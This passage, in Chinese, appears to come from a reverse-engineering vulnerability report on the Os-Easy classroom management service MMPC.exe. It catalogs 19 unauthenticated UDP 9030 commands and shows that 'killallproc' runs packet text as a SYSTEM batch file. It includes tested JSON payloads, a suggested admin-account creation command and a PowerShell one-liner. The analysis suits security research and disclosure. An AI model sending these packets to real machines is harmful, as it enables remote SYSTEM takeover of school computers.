| `Student.exe` | `FUN_004b1680` | `WritePrivateProfileStringW(L"TeaSide", L"Flag", L"1", 路径)` + `*(u32*)(this+0x590) = 1` | 切到教师身份（同函数内先 `FUN_0043df50()`/`FUN_004938a0()` 等一串初始化） |
| `Student.exe` | `FUN_0049d230` | 当 `FUN_0040b7e0()` 返回 `NULL` 时 `WritePrivateProfileStringW(L"TeaSide", L"Flag", L"0", 路径)` | 切回学生身份 |
| `UnInstall.exe` | 字符串序列 `'Uninstall.ini','Flag','Uninstall','TeaSide.ini','TeaSide'` | — | 卸载时清 `TeaSide` 状态（未逐字核实） |

`Student.exe` 内 `TeaSide.ini`/`Flag`/`TeaSide` 三元组共出现 **3 次**（VA `0x5870D4` 起的 `.rdata` 窗口），
`MultiMediaConfig.exe`/`MultiMediaConfigForTradition.exe`/`VideoTechConsole.exe` 也各含该三元组，
说明「教师端/学生端」是整套软件共享的一个**文件态角色标志**，而 MMPC 只在启动时读一次。

#### C.8.5 与其他结论的衔接

- `start-teacher` 的完整效果 = **写 `Flag=1`** + **以交互用户身份拉起 `Teacher.exe`**（`CreateProcessAsUserW`,
  `winsta0\\default`）。短期效果是屏幕上出现教师端界面；长期效果是下次服务启动后 MMPC 变成教师端。
- 教师端身份下 MMPC 不再 `SetProtectDirectory` / 不保护自身 ⇒ 后续对它的操控（含再次 9030 命令、
  乃至替换文件）阻力更低。
- 恢复方法：把 `TeaSide.ini` 的 `[TeaSide] Flag` 改回 `0`（或删除该键）后重启 MMPC 服务。

#### C.8.6 证据

| 事实 | 方法 | 证据 |
|---|---|---|
| `"Flag"` 字面量在 MMPC 内唯一 xref = `0x435397`（构造函数内） | `xrefs @0x46B0C0` | `ev_8bc7912f95cfcbb2f1bb19cd4f82914f7c5965c9399454c14ef9c5188bea81d8` |
| 构造函数完整体（7,187 code units / 412 指令 / 26 基本块 / 39 callees / 13 引用字符串） | `analyze_function @0x435230` | parent `ev_65ec4ce3e349ec72a7f37e7ff85432cfb99d9cd0f1f441b3752b7e72107d7950`；summary `ev_fdfeb0071d8508e37adea904b037e94687648b5217b2a2fc4d32afdefd94ac40` |
| `start-teacher` 写 `Flag=1` + 起 `Teacher.exe` | `analyze_function @0x43b930` | `ev_63c7d1d005338d79c9d622479ceae51bfd8b09e1907dc4ef834eed0df5fc1517` |
| `AntiHelper` 4 导出 / IOCTL 语义 | `inspect_native_exports` + `batch_decompile` | `ev_083f3fd66c896e7165b1c99944509d73dda523eb8a21a250c2d676e23a65c3de` / `ev_a8ce2fe1f18a71a298fb6af39d7330dac1e09cca821d3f2f8b1d534036392b74` |
| 学生端会写 `Flag=0/1` | Student.exe dump `0x49d230` / `0x4b1680` | 见 §C.8.4（REA 目标为 MMPC，Student.exe 侧仅 dump 级） |

### C.9 通过 UDP 9030 能下发的全部指令（19 条，逐条字段 + 动作）

**报文格式**：一条 **UDP 数据报** = 一段 UTF-8 JSON 文本，**≤1023 字节**（收包回调 `if (n && n < 0x400)`，
其余丢弃），**无长度前缀、无换行要求、无认证、无来源校验**。服务端**不回包**（除下面标注的 3 条信息查询），
处理完即弃。分派依据是 JSON 的 **`type`** 字符串（`FUN_00448880(json,"type")` + `FUN_004488c0` 判字符串类型 +
`FUN_00448000` 取值 + 19 次 `FUN_0041dc60(type,"<name>")` 比较）。

**全部被读取的 JSON 字段**（对 `FUN_00447250(local_3e8,"...")` 做全量提取，共 13 个）：
`type`、`teaIp`、`stuIp`、`exePath`、`time`、`cmd1`、`cmd3`、`broadcast`、`assist`、`desktop`、`ip`、`mac`、`filepath`。

| # | `type` | 附加字段 | 动作（逐字要点） | 执行身份 | 状态 |
|---|---|---|---|---|---|
| 1 | `npd-auto` | — | 日志 `start npd` → `FUN_00437ae0()` 起 `x86\DeviceControl_x86.exe` / `x64\DeviceControl_x64.exe`；`FUN_00438190("DEVICECONTROL_X86/X64.EXE")` 取 pid 存 `ctx+0x163` → `FUN_00437a40(pid)` = `AntiHelper!AddProcessPid`（交内核驱动保护）；日志 `start protect devicecontrol pid:%d` | SYSTEM | 已证实 |
| 2 | `quit-daemon` | — | `FUN_0043ab00(ctx,0)` → `ctx+0x118 = 0`：**关闭学生端守护**（3 秒定时器不再拉起 `Student.exe`） | SYSTEM | 已证实 |
| 3 | `daemon` | — | `ctx+0x48 = 0; FUN_0043ab00(ctx,1)` → `ctx+0x118 = 1`：**开启学生端守护** | SYSTEM | 已证实 |
| 4 | `multi-config` | `exePath` | 读 `exePath` → `FUN_0043afa0(path)`：取 `EXPLORER.EXE` 令牌 → `CreateProcessAsUserW(..., lpDesktop=L"winsta0\default")`，**以登录用户身份启动任意程序**；日志 `multiConfigPath:%s` | 登录用户 | 已证实 |
| 5 | `vdi` | `assist`、`desktop` | `FUN_00435200` 初始化两串 → `FUN_0043f080()`（内部比较 `"kvm"`）→ 若拿到对象则 `(**(*obj+4))()` 调用其虚函数；日志 `result:%s,client_ip:%s` | SYSTEM | 字段/调用已证实，**接口语义未逐字**（VDI/KVM 会话控制） |
| 6 | `quit` | — | `FUN_00444170(ctx)` → `FUN_0042c560(ctx+8)`：`LOCK` 置 `+0x1c/+0x20` 后 `PostQueuedCompletionStatus(...)` = **`io_context::stop()`**，MMPC 自身异步循环停摆 | SYSTEM | 已证实（管理服务 DoS） |
| 7 | `uninstall` | — | `ctx+0x48 = 1; FUN_00406230()`：读安装目录 `add.map`，逐行取规则名 → `L"MMC_"` 前缀去重（重复加 `_1`）→ `FUN_004059c0(name)`；日志 `FireWall Uninstall` ⇒ **批量删除防火墙规则** | SYSTEM | 已证实 |
| 8 | `start-teacher` | — | `FUN_0043b930()`：`WritePrivateProfileStringW(L"TeaSide",L"Flag",L"1",TeaSide.ini)` → `FUN_0043afa0(L"Teacher.exe")`（EXPLORER 令牌、`winsta0\default`）；日志 `start path:%s` | 登录用户 + **持久化写盘** | 已证实 + 实测（拉起 Teacher.exe） |
| 9 | `killallproc` | `cmd1`、`cmd3` | **把 `cmd3` 写入 `kill3.bat` 并 `CreateProcessW` 执行**；非 Win10 时再把 `cmd1` 写入 `kill1.bat` 并执行 | **SYSTEM（任意命令执行）** | **已逐字证实，见 §C.10** |
| 10 | `set-teaAndStu-ip` | `teaIp`、`stuIp` | 写入 `ctx+0x49` / `ctx+0x4f` + 日志 `teaIp:%s,stuIp:%s`；`ctx+0x55 != 0`（winlogon 桌面模式）时再 `FUN_0043a660()` 发 `{"vender_id":"oseasy.mmc.udp","id":"stop-deamon-multiclient","stop":N}` + `FUN_00439fb0()`（杀 `MultiClient.exe`/`AudioRender.exe`/`ScreenRender.exe`/`Barrage.exe`） | SYSTEM | 已证实（**不改变学生端连接目标**，见 §C.4.2） |
| 11 | `start-multiclient` | —（用 `ctx` 里已存的 `teaIp`/`stuIp`） | `ctx+0x55 == 0`：只发 `stop-deamon-multiclient`；`ctx+0x55 != 0`：拼 `MultiClient.exe <teaIp> <stuIp>` → `FUN_0043b510`（winlogon 令牌、`lpDesktop=L"winsta0\winlogon"`） | SYSTEM | 已证实；普通机房 `ctx+0x55 == 0` ⇒ 只杀不起 |
| 12 | `regedit-broadcast` | `broadcast`(数值) | `FUN_00447ae0` 取值 → `FUN_0043c460(val)`：`RegCreateKeyExW(HKLM,"SOFTWARE\OCloud")` + `RegSetValueExW("Broadcasting", REG_DWORD, val)`；日志 `broadcast state:%d` | SYSTEM | 已证实（**写 HKLM**） |
| 13 | `desktop-type` | — | 依 `ctx+0x15a` 取 `"vdi"` / `"non-vdi"`，用 `FUN_00430170(...)`（`async_send_to`）**回包给请求方** | SYSTEM | 已证实（**唯一会主动回包的 3 条之一**） |
| 14 | `terminal-mac` | — | 取 `ctx+0x15b` 处的 MAC 字符串，`async_send_to` **回包** | SYSTEM | 已证实 |
| 15 | `idv-terminal-mac` | — | `FUN_00438800(...)` 取终端标识后 `async_send_to` **回包** | SYSTEM | 已证实（同族分支） |
| 16 | `set-time` | `time` | `FUN_0043ba00()` 把 `time` 解析成 `SYSTEMTIME`（`FUN_0043a870`/`FUN_00431fb0`），成功则 `SetLocalTime(&st)` | SYSTEM | 已证实（**改系统时间**） |
| 17 | `kill-deviceControl` | — | `FUN_00437f80(ctx+0x163)`（`AntiHelper!DelProcessPid` 解保护）→ `FUN_004413b0(L"DeviceControl_x64.exe")` + `(L"DeviceControl_x86.exe")`（`OpenProcess(1)` + `TerminateProcess`） | SYSTEM | 已证实 |
| 18 | `kill-student` | — | `FUN_00437f80(ctx+0x162)`（解保护）→ `FUN_004413b0(L"Student.exe")`（`TerminateProcess`） | SYSTEM | 已证实 |
| 19 | `start-lissNet` | `ip`、`mac`、`filepath` | 按位数拼 `"x86\LISSNetInfoSniffer.exe "` 或 `"x64\..."` + `"<ip>" "<mac>" "<filepath>"` → `FUN_0043b3a0(cmdline)`（EXPLORER 令牌、`winsta0\default`）；日志 `start-lissNet:%s` | 登录用户 | 已证实；**值直接来自报文**（引号未转义，存在参数注入面） |

**其它行为**：
- **未知 `type`**：只打一行 `receive type:%s` 后什么都不做（实测：`__rea_probe_nonexistent__` 无任何新进程）。
- **非 JSON / 非对象 / `type` 非字符串**：`FUN_0044ac60` / `FUN_004488c0` 判定失败，直接丢弃。
- **`type` 之外还认 `assist`+`desktop` 两个字段**（仅 `vdi` 分支用，且要求两者同时存在）。
- **超长报文**：`n >= 0x400` 直接不处理（`if (!*ec && n && n < 0x400)`），**不会截断后执行**。
- **无回包的 16 条**：攻击者无法从响应判断是否成功，只能靠副作用（进程/时间/注册表/防火墙/文件）观察。

**按危害分级**：
- **任意代码执行（SYSTEM）**：**#9 `killallproc`** —— 报文内容被写进 `kill3.bat` 并用 `CreateProcessW` 执行，详见 §C.10。
- **以登录用户身份拉起程序**：#4 `multi-config`（任意 `exePath`）、#19 `start-lissNet`（固定程序 + 可控参数）。
- **持久化**：#8 `start-teacher`（写 `TeaSide.ini Flag=1`）、#12 `regedit-broadcast`（写 `HKLM\SOFTWARE\OCloud`）、
  #7 `uninstall`（删防火墙规则，为后续访问开路）。
- **可用性/破坏**：#2/#3 守护开关、#17/#18 杀进程、#16 改时间、#6 停服务。
- **信息泄露**：#13/#14/#15 回包 MAC / 桌面类型。

**证据**：分派器 `ev_880d412ceb9cd28b86c70b48676e5d41240e4035351775a68831aa0ea91324a2`；
`CreateProcessW` 启动器 `FUN_0043b8b0` + 注册表写入 `FUN_0043c460` 的 REA 批量反编译
`ev_61f97ccac39dde07e2c17b0daca42c322529421150b62412798edc2b91f373fa`；看门狗/开关 `ev_9a61d5fe…`；
`AntiHelper` IOCTL `ev_a8ce2fe1…`；`start-teacher` `ev_63c7d1d0…`；构造函数 `ev_65ec4ce3…`。

---

### C.10 `killallproc` 逐字追踪：报文内容直接写成 `.bat` 并执行（SYSTEM 任意命令执行）

**结论先给**：`{"type":"killallproc","cmd3":"<任意 cmd 文本>"}` 会被 MMPC（`SYSTEM` 服务）**原样写入
`kill3.bat` 并立即执行**。这就是一条**无认证、可远程触发的 SYSTEM 任意命令执行**。

#### C.10.1 参数映射（分派器 → 被调函数）

分派器 `FUN_00438b70` 的 `killallproc` 分支先把 JSON 两个字段转成 `std::wstring` 压栈：

```c
FUN_00447250(json,"cmd1") → FUN_00448000 → local_15c
FUN_00447250(json,"cmd3") → FUN_00448000 → local_174
FUN_004102a0(&uStack_4a8, local_174);   // 第 1 个实参 = cmd3
FUN_004102a0(auStack_4c0, local_15c);   // 第 2 个实参 = cmd1
FUN_0043a010();
```

被调函数 `FUN_0043a010` 用 `&stack0x0000001c`（第 1 实参 = **cmd3**）与 `&stack0x00000004`
（第 2 实参 = **cmd1**）：

#### C.10.2 `FUN_0043a010` 的逐字流程

```c
FUN_00407d60(&stack0x1c); FUN_00407d60(&stack0x04);
FUN_00415720("%s\n%s\n");                       // ① 日志打印 cmd3、cmd1

FUN_00404410(local_44);                          //    local_44 = ""（std::string）
local_170 = FUN_00415050(local_74, "kill3.bat");
FID_conflict_operator_(local_44, local_170);     //    local_44 = "kill3.bat"

// ② 以"输出文件流"打开 kill3.bat
FUN_00434280(local_340, L"kill3.bat", 2, 0x40, 1);
if (ofstream 打开成功) {
    local_190 = FUN_0041be10(local_bc, &stack0x1c);        // 取 cmd3 的 wstring
    pbVar3 = FUN_0042dde0(local_340, local_190);
    operator<<(pbVar3, FUN_004315e0);                      // 写 endl（'\n' + flush）
    FUN_0043e830(local_340);                                // ③ close()
}
FUN_0043b8b0(L"kill3.bat");                                 // ④ CreateProcessW 执行

if (FUN_00439ef0() == 0) {                     // ⑤ 非 Windows 10 才继续
    local_44 = "kill1.bat";
    FUN_00434280(local_290, L"kill1.bat", 2, 0x40, 1);
    if (打开成功) {
        local_15c = FUN_0041be10(local_11c, &stack0x00000004);   // 取 cmd1
        operator<<(FUN_0042dde0(local_290, local_15c), FUN_004315e0);
        FUN_0043e830(local_290);
    }
    FUN_0043b8b0(L"kill1.bat");
}
```

#### C.10.3 关键调用的语义（REA 逐个反编译确认）

| 函数 | 反编译结论 | 判定 |
|---|---|---|
| `FUN_00434280(this, path, 2, 0x40, 1)` | 构造 `std::basic_ofstream<wchar_t>`（`*(this+…)=std::basic_ofstream<wchar_t>::vftable`）→ `FUN_00408980(this+4, path, param_2 \| 2, param_3)` 打开 → 失败则 `setstate` | **写文件流（ofstream）**，不是 ifstream |
| `FUN_004315e0(stream)` | `widen('\n')` → `ostream::put` → `ostream::flush` | 就是 **`std::endl`** |
| `FUN_0043e830(stream)` | `FUN_00407eb0(stream+1)`，失败 `setstate` | **`basic_filebuf::close()`** |
| `FUN_0043b8b0(LPCTSTR cmdline)` | `CreateProcessW(NULL, cmdline, …, &si{cb=0x44, dwFlags=STARTF_USESHOWWINDOW, wShowWindow=0})`；失败日志 `RUN error %s` / `last error:%d` | **执行**，窗口**隐藏** |
| `FUN_00439ef0()` | `LoadLibraryW("ntdll.dll")` + `GetProcAddress("RtlGetNtVersionNumbers")` → 返回 `1` 仅当 `major==10 && minor==0` | **判是否是 Windows 10** |

⇒ 写入内容是 `cmd3` 本身 + 一个换行，**没有任何过滤、转义或白名单**。

#### C.10.4 触发条件与边界

- **报文**：`{"type":"killallproc","cmd3":"<任意 cmd 文本>"}`（`cmd1` 仅在非 Win10 上生效）。
- **写入路径**：`kill3.bat` 是**相对路径**，即 MMPC 服务的当前工作目录（Windows 服务默认 CWD 为
  `C:\Windows\System32`），`SYSTEM` 有写权限。
- **执行方式**：`CreateProcessW(NULL, "kill3.bat", …)` —— 由 `cmd.exe` 解释，窗口隐藏。
- **Win10/11**：`FUN_00439ef0()` 返回 1 ⇒ 跳过 `kill1.bat` 分支，**只用 `cmd3`**。
- **单包上限**：受 1023 字节限制，`cmd3` 实际可用长度约 1000 字节 —— 足够放入
  `powershell -NoP -W Hidden -C "<一行脚本>"` 或 `net user x y /add & net localgroup administrators x /add`。
- **可观测性**：不回包；只在 MMPC 日志留 `"%s\n%s\n"` 与 `RUN error %s`（失败时）。

#### C.10.5 危害定级修正

| 之前 | 现在 |
|---|---|
| 「9030 能让 SYSTEM 服务**拉起固定程序**（Teacher.exe / DeviceControl / LISS 嗅探）」 | 「9030 能让 SYSTEM 服务**执行任意命令行**（`killallproc` → 写 bat → `CreateProcessW`）」 |

因此 §C.4.4 的「链 A」应升级为：**LAN 任意主机 → UDP 9030 → SYSTEM 任意命令执行**，
不需要再由「冒充教师」或「改配置」中转。链 B（冒充教师 → 学生端用户态 RCE）仍然成立，但已不是最短路。

#### C.10.6 证据

| 事实 | 方法 | 证据 |
|---|---|---|
| `FUN_0043a010` 完整体（含 `ofstream` 打开、写入、`endl`、`close`、两次 `CreateProcessW`） | REA `procedure_pseudo_code @0x43a010` | `ev_fa0fc3f839af53cdee6d5a279203f1935d289843ac5f5e0fbe8c3b56c19f745c` |
| `FUN_00434280`=ofstream ctor、`FUN_004315e0`=`endl`、`FUN_0043e830`=`close`、`FUN_00439ef0`=`RtlGetNtVersionNumbers` | REA `batch_decompile @0x434280/0x4315e0/0x43e830/0x439ef0` | `ev_f7c2f2df53b3c68241764e84a41e7e362c091015a29d9b6b2cd0e8651827953d` |
| `FUN_0043b8b0` = `CreateProcessW(NULL, cmdline, …)`；`FUN_0043c460` = 写 `HKLM\SOFTWARE\OCloud\Broadcasting` | REA `batch_decompile @0x43b8b0/0x43c460` | `ev_61f97ccac39dde07e2c17b0daca42c322529421150b62412798edc2b91f373fa` |
| `killallproc` 分支读取 `cmd1`/`cmd3` 并压栈 | REA `analyze_function @0x438b70` | `ev_880d412ceb9cd28b86c70b48676e5d41240e4035351775a68831aa0ea91324a2` |
| `FUN_00408980` = `std::_Fiopen(path, mode, _Prot)`，`0x40` 是 `_Prot` | REA `procedure_pseudo_code @0x408980` | `ev_2cc6b23945d8c4f84d80d302e851a5c0ca4b3a420186b12de92269faa52496dc` |
| `kill3.bat` 落盘 = MMPC 安装目录；Win10 上 `kill1.bat` 不生成 | Action run `42438005831`（bat 扫描 + `cmd1only` 反证） | artifact `portcheck_output`：`report.json → mmpc_probe.via_lan.bats_after` |

#### C.10.7 运行时实测：**已确认 SYSTEM 任意命令执行**（2026-11-08）

**都在一台真实的 Os-Easy 安装机上完成**（GitHub Actions `windows-latest`，Os-Easy 完整版，
`MMPC.exe` 以 Windows 服务方式安装并启动，`SYSTEM` 身份）。探针只发 UDP 数据报，不发任何其他请求。

报文 1（经**回环地址**）：
```json
{"type":"killallproc","cmd3":"echo KILLPROC_OK> C:\\Windows\\Temp\\oe_killproc.txt & whoami> C:\\Windows\\Temp\\oe_whoami.txt & echo %USERNAME%/%USERDOMAIN%>> C:\\Windows\\Temp\\oe_whoami.txt"}
```
报文 2（同一载荷，经**本机 LAN 网卡 IP `10.1.0.18`**，等价于「机房内另一台机器发来」）：
同上。

结果（两条路径都成功，且**都不回包**）：

```
MARKERS: [('C:\Windows\Temp\oe_killproc.txt', 'KILLPROC_OK'),
          ('C:\Windows\Temp\oe_whoami.txt',   'nt authority\system
runnervmm7ud1$/WORKGROUP')]
```

| 判据 | 结果 | 含义 |
|---|---|---|
| `C:\Windows\Temp\oe_killproc.txt` | 内容 `KILLPROC_OK` | `cmd3` 里的命令确实被执行 |
| `C:\Windows\Temp\oe_whoami.txt` | 第一行 **`nt authority\system`** | 执行身份 = **SYSTEM** |
| 同上第二行 | `runnervmm7ud1$/WORKGROUP` | 是 runner 的机器账号 |
| 进程快照 | 无新派生进程（`new_procs={}`） | `bat` → `cmd.exe` 很快退出，进程差分抓不到，只能靠文件判据 |
| 回包 | `timeout/no-reply` | 攻击者得不到任何响应 |

**⇒ 至此 `killallproc` 从「静态已证实」升级为「静态 + 实测双重证实」：
一个无认证的 UDP 数据报即可让 `MMPC.exe`（SYSTEM 服务）以 SYSTEM 权限执行任意命令行。**

#### C.10.8 三项补充核实（2026-11-08 第二轮，REA + Action）

**① `.bat` 落盘位置：Os-Easy 安装目录（不是 System32）**

第二轮探针在发包前记录候选目录，发包后重新扫描 `kill3.bat` / `kill1.bat`：

```json
"mmpc_image":      "D:\\a\\Os-Easy\\Os-Easy\\os-easy multicast teaching system\\MMPC.exe"
"bats_before":     []
"bats_after":      ["D:\\a\\Os-Easy\\Os-Easy\\os-easy multicast teaching system\\kill3.bat"]
                   size=154  mtime=2026-11-08T02:20:13
                   preview='echo KILLPROC_OK> C:\\Windows\\Temp\\oe_killproc.txt & whoami> ... \n'
```

⇒ **`kill3.bat` 写在 `MMPC.exe` 同目录（安装目录）**，即 MMPC 服务把自己的 CWD 设成了安装目录
（不是 Windows 服务的默认 `C:\Windows\System32`）。这有两个后果：
- 攻击者可反复覆盖该文件，且脚本与主程序同目录 ⇒ **可持久化**（下次触发仍读同一路径）；
- 若安装目录对普通用户可写（部分机房部署把程序放在非 `Program Files` 路径），普通用户也能直接投毒。

**② `FUN_00408980` 的第三个参数 `0x40` = `_Prot`（共享模式），不是 openmode 位**

REA 反编译 `FUN_00408980`（`ev_2cc6b23945d8c4f84d80d302e851a5c0ca4b3a420186b12de92269faa52496dc`）：

```c
if (*(int *)((int)this + 0x4c) == 0 &&
    (local_18 = std::_Fiopen(param_1, param_2, param_3), local_18 != 0)) {
    FUN_00406eb0(local_14, local_18, 1);        // bind filebuf
    ...
}
```
即直接调用 `std::_Fiopen(path, mode, _Prot)`：
- `param_2`（openmode）= `FUN_00434280` 传入的 `param_2 | 2`，其中 `2 = ios::out`；
- `param_3 = 0x40` **是 MSVC 的 `_Prot`（共享/保护）实参，取 `_SH_DENYNO`（0x40）**，与打开模式无关。

**关于截断**：`ios::out` 单独使用（无 `ios::in`）时 MSVC `_Fiopen` 隐含 `_O_CREAT | _O_TRUNC`。
实测印证：`killallproc cmd1only` 把已存在的 154 字节 `kill3.bat` **截成 2 字节**（内容只剩 `"\n"`），
说明**每次触发都会先清空旧文件**，不存在「旧内容残留被连带执行」。

**③ `cmd1` / `kill1.bat` 分支：在 Win10 上确实不执行（实测反证）**

- 实测环境 `sys.getwindowsversion()` = **10.0.26100**（platform 2），`RtlGetNtVersionNumbers` 亦返回 `10.0`
  ⇒ `FUN_00439ef0()` 返回 `1` ⇒ `if (FUN_00439ef0() == 0)` 不成立，`kill1.bat` 分支整体跳过。
- 实测报文 `{"type":"killallproc","cmd1":"echo ONLY_CMD1> C:\\Windows\\Temp\\oe_cmd1only.txt"}`
  （**只给 `cmd1`、不给 `cmd3`**）：
  - `oe_cmd1only.txt` **未生成**（marker 列表里没有它）；
  - `kill1.bat` **从未出现在任何候选目录**；
  - 副作用：`kill3.bat` 被截成 2 字节（只有空行）——因为缺 `cmd3` 时写的是空串 + `endl`。

⇒ **Win10/11（含 Server 2016+）上 `cmd1` 完全无效**，攻击者只需要、也只能用 `cmd3`；
`cmd1` 只在 Windows 7/8/8.1（`major != 10`）上生效。附带结论：**只发 `cmd1` 会清空 `kill3.bat`**
（把管理员原本的清理脚本清成空行），可用于破坏既有脚本。

#### C.10.9 仍未覆盖

1. **杀软/EDR**：`SYSTEM` 写安装目录 `.bat` 并执行属高告警行为；本次 runner 无第三方 AV，真实机房需另测。
2. **Windows 7/8 分支**：`cmd1` → `kill1.bat` 的运行时行为无法在 GitHub 托管 runner 上复现（只有 Win10+ 镜像），
   目前结论为**静态逐字 + 分支条件实测反证**（在 Win10 上确认不执行）。

#### C.10.10 `kill1.bat` / `kill3.bat` 的本来用途（它们不是随软件发布的文件）

**① 不是安装包自带的文件。** 对完整仓库树（`GitHub git/trees?recursive=1`，2,433 条目）检索 `kill*.bat` 无结果；
样本安装目录里也没有。全样本做 ASCII + UTF-16 双编码扫描，**只有 `MMPC.exe` 引用了 `kill1.bat` / `kill3.bat`**。
⇒ 两个文件都是 **`killallproc` 运行时用 `ofstream` 现造出来的临时脚本**（`_O_CREAT`），用完留在安装目录。

**② 正常业务里它们的内容是什么。** 发这条命令的是 **`Student.exe`** 自己：

`FUN_004a3770`（REA `procedure_pseudo_code`，证据 `ev_21472ce40d83ca5f53a06bf214ae1a7ffff748e9e09e789dcb39ae1812635972`）构造：

```c
json["type"] = "killallproc";
json["cmd1"] = 第 1 个入参;          // DAT_0058b4c4 = "cmd1"
json["cmd3"] = 第 2 个入参;          // DAT_0058b4cc = "cmd3"
// 目标：127.0.0.1 : 0x2346(9030)
```

它由 `FUN_00493a80`（学生端消息分派器，51,178 字符）在某个清理节点调用。而 `cmd1`/`cmd3` 的内容模板
在同一函数内构造，字面量如下：

| 字面量 | VA（file offset） | 用途 |
|---|---|---|
| `taskkill /F /FI "USERNAME eq ` | `0x5896B0`（`0x1880B0`） | 命令头：按**用户名**批量结束进程（`cmd3` 用） |
| ` /FI "IMAGENAME ne ` | `0x5896D4`（`0x1880D4`） | 追加「排除某镜像名」过滤条件 |
| `" /FI "IMAGENAME ne explorer.exe" /FI "IMAGENAME ne dwm.exe"` | `0x589670`（`0x188070`） | 固定排除 **explorer.exe** 与 **dwm.exe**（保住桌面外壳） |
| `protectPaths` | `0x58965C`（`0x18805C`） | 配置文件里的「受保护镜像路径」列表，逐项再拼 `/FI "IMAGENAME ne <名字>"` |
| `taskkill /F /FI "USERNAME eq %s" /IM explorer.exe`（**UTF-16**） | `0x5896E8`（`0x1880E8`） | **`cmd1` 的宽字符模板**：`%s` 替换为当前用户名，只杀 explorer.exe |
| `start explorer.exe` / `%s`（**UTF-16**） | `0x58974C` / `0x589774`（`0x18814C` / `0x188174`） | 杀完进程后重启外壳（`Student.exe` 随后 `WinExec("C:\Windows\explorer.exe",5)`） |

REA 指令级证据：`0x49510A` = `PUSH 0x5896B0`（`ev_46df11164fa210f6433f3fade8ef7cddae13b3ac05182ebd2b2e107ef4d63d98`），
即该模板作为实参传入字符串拼接。

⇒ **本来的语义就是「杀光某个用户的所有进程，但保留 explorer.exe / dwm.exe 以及 `protectPaths` 里的受保护程序」**
（这正是命令名 `killallproc` = kill all processes 的含义）。典型场景：学生端注销/切换用户/清理残留进程。

**③ 两个文件的分工（与执行分支对应）。** `MMPC.exe` 的 `FUN_0043a010`：

| 文件 | 内容来源 | 何时执行 |
|---|---|---|
| `kill3.bat` | 报文 `cmd3` | **总是执行**（每次 `killallproc` 都会重写并执行） |
| `kill1.bat` | 报文 `cmd1` | 仅当 `FUN_00439ef0() == 0`，即 **非 Windows 10**（Win7/8/8.1） |

**已逐字确定（2026-11-08，REA 指令级复核）：两串内容与「版本适配」无关，而是功能互补的一对。**

`cmd1` 与 `cmd3` 都由 `Student.exe!FUN_00493a80` 用 `GetUserNameW` 取当前登录用户名后拼出
（拼接点 `0x4950BD` 调 `[0x57401C]`；字面量 `taskkill…` 见 §C.10 ②表），**两者每次都同时发送**：

| 字段 | 实际内容（`<U>` = 当前登录用户名） | 作用 |
|---|---|---|
| `cmd1` | `taskkill /F /FI "USERNAME eq <U>" /IM explorer.exe` | **只杀** explorer.exe —— 「重启桌面外壳」 |
| `cmd3` | `taskkill /F /FI "USERNAME eq <U>" /FI "IMAGENAME ne explorer.exe" /FI "IMAGENAME ne dwm.exe"` + 对 `protectPaths` 每一项追加 ` /FI "IMAGENAME ne <项>"` | **杀该用户其余全部进程**，但保住 explorer.exe / dwm.exe / 受保护程序 |

⇒ 一对组合的语义是「把用户态进程清干净、但保住外壳，再单独重启外壳」：Win10 上只跑 `cmd3`
（`cmd1` 被 `FUN_00439ef0()` 跳过），因此不会杀 explorer；Win7/8 额外跑 `cmd1` 把 explorer 杀掉，
由 `Student.exe` 随后的 `WinExec("C:\\Windows\\explorer.exe",5)` 重新拉起 —— 用作旧系统的桌面刷新。
所以 **不是「两套 taskkill 适配 `/FI` 能力差异」**（原推断已推翻），差异在于**杀 explorer 还是杀除 explorer 以外的全部**。

占位符细节：`cmd1` 的模板是宽字符 `taskkill /F /FI "USERNAME eq %s" /IM explorer.exe`（`0x5896E8`，
`%s` 由用户名替换）；`cmd3` 走运行时拼接，固定尾串是**一条完整字符串**
`" /FI "IMAGENAME ne explorer.exe" /FI "IMAGENAME ne dwm.exe"`（`0x589670`）。注意 `0x589690`
（`" /FI "IMAGENAME ne dwm.exe"`）只是该长串的**中段**，本身没有独立 xref —— 不要误判为「未被引用的死串」。

**字段缺失/类型异常的行为（本轮新增）：**`MMPC!FUN_00448000` 实现 `json.get<std::string>()`，
`type==0`（null）分支**返回空串而不抛异常**；而 `json["cmd1"]`（`FUN_00447250`）在键不存在时会先插入 null。
因此只发 `{"type":"killallproc"}` 会写两个**空**的 bat 并照常 `CreateProcessW`（无害空脚本、不报错）。
反之若把 `cmd1`/`cmd3` 传成**数字**，`get<std::string>()` 走 default 分支 `FUN_00449290`（`no_return`/throw）
⇒ 接收线程内抛异常，可作为廉价 DoS 探针。

**④ 为什么这很重要（与攻击面的关系）。** 因为 `cmd3`/`cmd1` 由报文完全控制、且写入路径就在安装目录，
原本「清理残留进程」的机制被平移成了「**写任意脚本并以 SYSTEM 执行**」：
- 文件与主程序同目录 ⇒ 攻击者可反复覆盖、可持久化；
- 文件名固定（`kill1.bat`/`kill3.bat`）⇒ 便于反复投毒，也便于防御方做文件完整性监控。

**已闭合（2026-11-08）：** 原先遗留的「`cmd1` 与 `cmd3` 两串在正常流程中的具体差异字段未逐字对比」
已用 REA 逐条钉死——`cmd1` = 只杀 explorer 的单条 `taskkill`，`cmd3` = 排除 explorer/dwm/`protectPaths`
的批量 `taskkill`（见上方表格）。参数传输路径也已在指令级确认：

- 发送侧 `Student.exe!FUN_004a3770`：`0x4A37F8`=`PUSH 0x58B4C4("cmd1")`、`0x4A382C`=`PUSH 0x58B4CC("cmd3")`，
  目标 `127.0.0.1:0x2346(9030)`（证据 `ev_5098c75b8107d1ff4006f04a6c9992496f7582cc55262cbdbbce89351fc6e8d6`）。
- 调用点 `0x495405` 前：先为 `[-0xDD0]` 开临时串、再为 `[-0xDB8]` 开临时串 ⇒ 第一个实参=`cmd1`（`-0xDB8`）、
  第二个实参=`cmd3`（`-0xDD0`）；两串在发送前都由 `FUN_0045D930` 从宽字符转成窄字符
  （证据 `ev_9ba8913f54c7a7bcdc360f1ae1e87592694e5e8588564fb13403c3baf39b75fe`）。
- 接收侧 `MMPC.exe!FUN_00438B70`：`0x43905A` 取 `cmd1`→`[-0x158]`、`0x43907C` 取 `cmd3`→`[-0x170]`；
  `0x4390A9` 先把 `cmd3` 拷进第一个临时串、`0x4390CA` 再把 `cmd1` 拷进第二个 ⇒
  `FUN_0043A010` 的 **arg1=cmd1、arg2=cmd3**，其中 `kill1.bat`←arg1（`0x43A403` 的 `[EBP+0x8]`）、
  `kill3.bat`←arg2（`0x43A1AC` 的 `[EBP+0x20]`）。即 **`cmd1`→`kill1.bat`、`cmd3`→`kill3.bat` 与 JSON 键名完全对应**
  （证据 `ev_9615f2fe868185e970873f2fbb3801ba11b55dab64d69460f47cc611b2f371ee`；
